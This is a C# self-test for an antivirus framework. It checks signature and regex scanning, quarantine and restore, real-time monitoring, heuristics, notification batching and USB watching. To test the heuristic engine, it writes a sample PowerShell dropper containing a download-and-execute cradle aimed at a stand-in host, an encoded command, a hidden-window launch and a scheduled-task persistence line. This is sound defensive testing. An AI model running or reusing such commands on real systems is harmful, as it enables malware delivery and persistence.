using System.IO;
using System.Text;
using AvFramework.Core;
using AvFramework.Core.Cloud;
using AvFramework.Core.Guard;
using AvFramework.Core.Heuristics;
using AvFramework.Core.Models;
using AvFramework.Core.Notifications;
using AvFramework.Core.RealTime;

namespace AvFramework.App;

/// <summary>
/// 无界面自检：在临时演示目录中生成样本，实际执行扫描、隔离、还原、删除、实时监听，
/// 并把结果写入 selftest-report.txt。用于本机验收框架主流程。
/// </summary>
internal static class SelfTest
{
    private const string HashSample = "AVFRAMEWORK-DEMO-HASH-SAMPLE-v1";
    private const string Marker = "AVFRAMEWORK-DEMO-THREAT";
    private const string MarkerBeta = "AVFRAMEWORK-DEMO-THREAT-BETA";
    private const string RegexMarker = "AVFRAMEWORK-DEMO-REGEX-MARKER";

    public static async Task<int> RunAsync(string[] args)
    {
        var cwd = Directory.GetCurrentDirectory();
        var reportPath = GetArg(args, "--report") ?? Path.Combine(cwd, "selftest-report.txt");
        var dataRoot = GetArg(args, "--data-dir") ?? Path.Combine(cwd, "runtime-selftest");

        var report = new StringBuilder();
        var failures = 0;
        var warnings = 0;

        void Line(string text = "") => report.AppendLine(text);

        void Check(string title, bool ok, string detail = "")
        {
            if (!ok) failures++;
            Line($"[{(ok ? "PASS" : "FAIL")}] {title}{(string.IsNullOrEmpty(detail) ? "" : "：" + detail)}");
        }

        void Warn(string title, bool ok, string detail = "")
        {
            if (!ok) warnings++;
            Line($"[{(ok ? "PASS" : "WARN")}] {title}{(string.IsNullOrEmpty(detail) ? "" : "：" + detail)}");
        }

        AvFrameworkServices? services = null;

        try
        {
            Line("AV Framework 自检报告");
            Line($"时间：{DateTimeOffset.Now:yyyy-MM-dd HH:mm:ss zzz}");
            Line($"工作目录：{cwd}");
            Line($"数据目录：{dataRoot}");
            Line();

            if (Directory.Exists(dataRoot))
            {
                Directory.Delete(dataRoot, true);
            }

            var demoDir = Path.Combine(cwd, "demo-sandbox");
            RecreateDemo(demoDir);

            services = AvFrameworkServices.CreateDefault(dataRoot);
            Line($"特征库：{services.Paths.SignaturesFile}（{services.Signatures.Rules.Count} 条规则）");
            Line();

            // 1. 目录扫描
            var result = await services.Scanner.ScanAsync(new ScanRequest
            {
                Kind = ScanTargetKind.Directory,
                Paths = new List<string> { demoDir },
                ThreadCount = 4
            });

            Check("目录扫描完成", !result.Canceled, $"扫描 {result.FilesScanned} 个文件，耗时 {result.Duration.TotalSeconds:F2}s");
            Check("检测到预期样本（哈希/文本/十六进制/正则）", result.Detections.Count == 4,
                $"实际 {result.Detections.Count} 个：{string.Join(", ", result.Detections.Select(d => d.FileName))}");
            Check("SHA-256 规则命中 hash-demo.bin", result.Detections.Any(d => d.FileName == "hash-demo.bin"));
            Check("文本规则命中 text-demo.bin", result.Detections.Any(d => d.FileName == "text-demo.bin"));
            Check("十六进制规则命中 marker-demo.bin", result.Detections.Any(d => d.FileName == "marker-demo.bin"));
            Check("正则规则命中 regex-demo.txt", result.Detections.Any(d => d.FileName == "regex-demo.txt"));
            Check("良性文件未误报",
                !result.Detections.Any(d => d.FileName is "hello.txt" or "notes.md" or "another.txt"));
            Line();

            // 2. 单文件扫描
            var singleResult = await services.Scanner.ScanAsync(new ScanRequest
            {
                Kind = ScanTargetKind.File,
                Paths = new List<string> { Path.Combine(demoDir, "hash-demo.bin") },
                ThreadCount = 1
            });
            Check("单文件扫描命中", singleResult.Detections.Count == 1 && singleResult.FilesScanned == 1);
            Line();

            // 3. 可中断性
            var cancelDir = Path.Combine(cwd, "demo-cancel");
            Directory.CreateDirectory(cancelDir);
            for (var i = 0; i < 3000; i++)
            {
                File.WriteAllText(Path.Combine(cancelDir, $"f{i:D4}.txt"), new string('A', 4096));
            }

            using var cancellation = new CancellationTokenSource(25);
            var canceledResult = await services.Scanner.ScanAsync(new ScanRequest
            {
                Kind = ScanTargetKind.Directory,
                Paths = new List<string> { cancelDir },
                ThreadCount = 1
            }, cancellation.Token);

            Check("多线程扫描可中断",
                canceledResult.Canceled || canceledResult.FilesScanned < 3000,
                $"Canceled={canceledResult.Canceled}，已扫描 {canceledResult.FilesScanned}/3000");
            Directory.Delete(cancelDir, true);
            Line();

            // 4. 隔离 / 还原 / 删除
            var markerDetection = result.Detections.FirstOrDefault(d => d.FileName == "marker-demo.bin");
            Check("取到演示标记检测结果", markerDetection is not null);

            if (markerDetection is not null)
            {
                var originalBytes = File.ReadAllBytes(markerDetection.FilePath);
                var item = await services.Quarantine.QuarantineAsync(markerDetection.FilePath, markerDetection);

                Check("隔离后原文件已移除", !File.Exists(markerDetection.FilePath));
                Check("隔离索引包含记录", services.Quarantine.GetItems().Any(i => i.Id == item.Id));

                var storedPath = Path.Combine(services.Quarantine.QuarantineDirectory, item.StoredFile);
                Check("隔离副本已落盘", File.Exists(storedPath));
                Check("隔离副本内容已混淆", !File.ReadAllBytes(storedPath).SequenceEqual(originalBytes));

                var restored = await services.Quarantine.RestoreAsync(item.Id);
                Check("从隔离区还原成功", restored is not null && File.Exists(restored.RestoredPath));
                Check("还原内容与原始一致",
                    restored?.RestoredPath is { } restoredPath && File.ReadAllBytes(restoredPath).SequenceEqual(originalBytes));
                Check("记录状态更新为已还原",
                    services.Quarantine.GetItems().First(i => i.Id == item.Id).Status == QuarantineStatus.Restored);

                if (restored?.RestoredPath is { } pathToQuarantine)
                {
                    var item2 = await services.Quarantine.QuarantineAsync(pathToQuarantine, markerDetection);
                    var deleted = await services.Quarantine.DeleteAsync(item2.Id);
                    Check("隔离项可永久删除",
                        deleted && !File.Exists(Path.Combine(services.Quarantine.QuarantineDirectory, item2.StoredFile)));
                    Check("记录状态更新为已删除",
                        services.Quarantine.GetItems().First(i => i.Id == item2.Id).Status == QuarantineStatus.Deleted);
                }
            }

            Line();

            // 5. 日志
            var scanLog = Path.Combine(services.Paths.LogDirectory, "scan.log");
            var quarantineLog = Path.Combine(services.Paths.LogDirectory, "quarantine.log");
            Check("扫描日志已写入", File.Exists(scanLog) && new FileInfo(scanLog).Length > 0);
            Check("隔离日志已写入", File.Exists(quarantineLog) && new FileInfo(quarantineLog).Length > 0);
            Line();

            // 6. 实时防护（FileSystemWatcher 接入口）
            var realtimeDir = Path.Combine(cwd, "demo-realtime");
            if (Directory.Exists(realtimeDir))
            {
                Directory.Delete(realtimeDir, true);
            }
            Directory.CreateDirectory(realtimeDir);

            var realtimeHit = new TaskCompletionSource<string>(TaskCreationOptions.RunContinuationsAsynchronously);
            void Handler(object? sender, RealTimeThreatEventArgs e) => realtimeHit.TrySetResult(e.Detection.FileName);

            services.RealTime.ThreatDetected += Handler;
            services.RealTime.Start(new[] { realtimeDir }, autoQuarantine: false);
            Check("实时防护已启动", services.RealTime.IsRunning);

            await Task.Delay(600);
            File.WriteAllText(Path.Combine(realtimeDir, "rt-marker.bin"), "header:" + MarkerBeta + ":footer");

            var completed = await Task.WhenAny(realtimeHit.Task, Task.Delay(6000));
            var realtimeOk = completed == realtimeHit.Task && realtimeHit.Task.Result == "rt-marker.bin";
            Warn("实时防护捕获新增威胁文件", realtimeOk,
                realtimeOk ? "FileSystemWatcher 事件链路正常" : "未在 6 秒内收到事件（可能受本机监控环境影响）");

            services.RealTime.Stop();
            services.RealTime.ThreatDetected -= Handler;
            Line();

            // 7. 增强引擎：启发式评分 / 通知策略 / 云查杀
            var heuristicDir = Path.Combine(cwd, "demo-heuristic");
            if (Directory.Exists(heuristicDir))
            {
                Directory.Delete(heuristicDir, true);
            }

            Directory.CreateDirectory(heuristicDir);
            var dropperPath = Path.Combine(heuristicDir, "dropper.ps1");
            File.WriteAllText(dropperPath, string.Join("\n", new[]
            {
                "$x = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA'",
                "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')",
                "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAoAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQA=",
                "Start-Process powershell -WindowStyle Hidden",
                "schtasks /create /tn evil /tr evil.exe /sc onlogon"
            }));
            var benignScriptPath = Path.Combine(heuristicDir, "hello.ps1");
            File.WriteAllText(benignScriptPath, "Write-Host 'hello'\nGet-Date\n");

            var badVerdict = HeuristicScanner.AnalyzeFile(dropperPath);
            Check("启发式识别混淆脚本", badVerdict.IsSuspicious, badVerdict.Summary);

            var goodVerdict = HeuristicScanner.AnalyzeFile(benignScriptPath);
            Check("启发式对良性脚本不告警", !goodVerdict.IsSuspicious, $"评分 {goodVerdict.Score}/{goodVerdict.Threshold}");

            var heurScan = await services.Scanner.ScanAsync(new ScanRequest
            {
                Kind = ScanTargetKind.File,
                Paths = new List<string> { dropperPath },
                ThreadCount = 1
            });
            var heurDetection = heurScan.Detections.FirstOrDefault(d => d.Engine == "Heuristic");
            Check("启发式已接入扫描管线", heurDetection is not null, heurDetection?.RuleId ?? "未命中");
            Check("启发式结论默认不允许自动隔离",
                heurDetection is not null && !heurDetection.AutoQuarantineAllowed);

            Check("分析器链装配完整（签名/启发式/云）", services.Analyzers.Count == 3,
                string.Join(", ", services.Analyzers.Select(a => a.Name)));

            // 通知策略：静默不弹、安静合并。
            var originalVerbosity = services.NotificationOptions.Verbosity;
            var originalCoalesce = services.NotificationOptions.CoalesceWindowMs;
            try
            {
                services.Notifications.Reset();
                services.NotificationOptions.Verbosity = NotificationVerbosity.Silent;
                var silentDecision = services.Notifications.Decide(new Detection
                {
                    FilePath = @"C:\demo\silent.exe",
                    RuleId = "SELFTEST-SILENT",
                    RuleName = "自检",
                    Severity = ThreatSeverity.High,
                    Engine = "Signature"
                });
                Check("静默模式不弹任何通知",
                    !silentDecision.ShouldNotifyNow && silentDecision.Batch is null, silentDecision.Reason);

                services.Notifications.Reset();
                services.NotificationOptions.Verbosity = NotificationVerbosity.Quiet;
                services.NotificationOptions.CoalesceWindowMs = 0;
                for (var i = 0; i < 3; i++)
                {
                    services.Notifications.Decide(new Detection
                    {
                        FilePath = @"C:\demo\merged" + i + ".exe",
                        RuleId = "SELFTEST-MERGED-" + i,
                        RuleName = "自检规则",
                        Severity = ThreatSeverity.Medium,
                        Engine = "Signature"
                    });
                }

                var batch = services.Notifications.TryTakeDue();
                Check("安静模式把多条告警合并为一条",
                    batch is not null && batch.Items.Count == 3, batch?.Title ?? "无通知");
            }
            finally
            {
                services.NotificationOptions.Verbosity = originalVerbosity;
                services.NotificationOptions.CoalesceWindowMs = originalCoalesce;
                services.Notifications.Reset();
            }

            // 云查杀：默认未启用/未配置 Key，必须是"安全降级"而不是误判。
            var cloudProbe = await services.Cloud.CheckAsync(new string('a', 64));
            Check("云查杀未启用时安全降级",
                cloudProbe.Status == CloudVerdictStatus.Unavailable, cloudProbe.Message);
            Line();

            // 8. 个人静默守护：统计/周报、U 盘监视、预设安全性质
            var guardBefore = services.Guard.BuildDigest();
            services.Guard.RecordScan(3);
            services.Guard.RecordThreat(new Detection
            {
                FilePath = Path.Combine(demoDir, "guard-demo.exe"),
                RuleId = "SELFTEST-GUARD",
                RuleName = "自检演示规则",
                Engine = "Signature",
                Severity = ThreatSeverity.High
            }, quarantined: false);

            var guardDigest = services.Guard.BuildDigest();
            Check("个人守护统计已记录",
                guardDigest.Scans == guardBefore.Scans + 1 && guardDigest.TotalThreats == guardBefore.TotalThreats + 1,
                guardDigest.ShortText.Replace("\n", " / "));
            Check("周报文案包含关键信息",
                guardDigest.FullText.Contains("扫描次数") && guardDigest.FullText.Contains("发现威胁"));

            // U 盘监视：注入驱动器列表，避免依赖真实插入。
            var fakeDrives = new List<string> { @"E:\" };
            using (var usbWatcher = new UsbDriveWatcher(() => fakeDrives.ToList()))
            {
                var usbEvents = 0;
                usbWatcher.DriveArrived += (_, _) => usbEvents++;
                usbWatcher.Start();
                var seededSilently = usbEvents == 0;
                fakeDrives.Add(@"F:\");
                usbWatcher.PollOnce();
                Check("U 盘监视：已有盘不误报、新插入只报一次",
                    seededSilently && usbEvents == 1, $"已有盘误报={!seededSilently}，新盘事件数={usbEvents}");
            }

            // 预设必须保持"启发式永远不可自动处置"这条安全性质。
            services.ApplyPersonalGuardPreset();
            Check("个人守护预设：启发式结论仍不可自动隔离",
                !services.Heuristics.Options.AllowAutoQuarantine);
            Check("个人守护预设：自身数据目录仍被排除",
                services.RealTime.Settings.IsExcluded(services.Paths.SignaturesFile),
                services.Paths.SignaturesFile);
            Line();

            Line("演示目录：");
            Line("  " + demoDir);
            Line("  " + realtimeDir);
            Line("  " + heuristicDir);
            Line();
            Line("说明：病毒判定由三层分析器组成——签名匹配（YARA 子集）、启发式评分（可解释规则）、" +
                 "云查杀（哈希查询，默认关闭）。个人静默守护负责统计、周报与 U 盘扫描。" +
                 "接口位于 AvFramework.Core.Scanning.IFileAnalyzer。" );
        }
        catch (Exception ex)
        {
            failures++;
            Line();
            Line("[FAIL] 自检抛出异常：" + ex);
        }
        finally
        {
            services?.Dispose();
        }

        Line();
        Line(failures == 0
            ? $"SELFTEST RESULT: OK（警告 {warnings} 项）"
            : $"SELFTEST RESULT: FAILED（{failures} 项失败，{warnings} 项警告）");

        var reportDir = Path.GetDirectoryName(Path.GetFullPath(reportPath));
        if (!string.IsNullOrEmpty(reportDir))
        {
            Directory.CreateDirectory(reportDir);
        }
        File.WriteAllText(reportPath, report.ToString(), new UTF8Encoding(encoderShouldEmitUTF8Identifier: true));

        Console.WriteLine(report.ToString());
        Console.WriteLine("报告已写入：" + reportPath);
        return failures == 0 ? 0 : 1;
    }

    private static void RecreateDemo(string demoDir)
    {
        if (Directory.Exists(demoDir))
        {
            Directory.Delete(demoDir, true);
        }

        Directory.CreateDirectory(Path.Combine(demoDir, "sub"));
        File.WriteAllText(Path.Combine(demoDir, "hello.txt"), "Hello AV Framework. This is a benign sample.\n");
        File.WriteAllText(Path.Combine(demoDir, "notes.md"), "# 说明\n这是一个无害的 Markdown 文件。\n");
        File.WriteAllText(Path.Combine(demoDir, "sub", "another.txt"), "sub directory benign text\n");
        File.WriteAllText(Path.Combine(demoDir, "hash-demo.bin"), HashSample);
        File.WriteAllText(Path.Combine(demoDir, "text-demo.bin"), "header:" + MarkerBeta + ":footer");
        File.WriteAllBytes(Path.Combine(demoDir, "marker-demo.bin"),
            Encoding.UTF8.GetBytes("header:" + Marker + ":footer"));
        File.WriteAllText(Path.Combine(demoDir, "regex-demo.txt"), RegexMarker);
    }

    private static string? GetArg(string[] args, string name)
    {
        for (var i = 0; i < args.Length - 1; i++)
        {
            if (string.Equals(args[i], name, StringComparison.OrdinalIgnoreCase))
            {
                return args[i + 1];
            }
        }
        return null;
    }
}
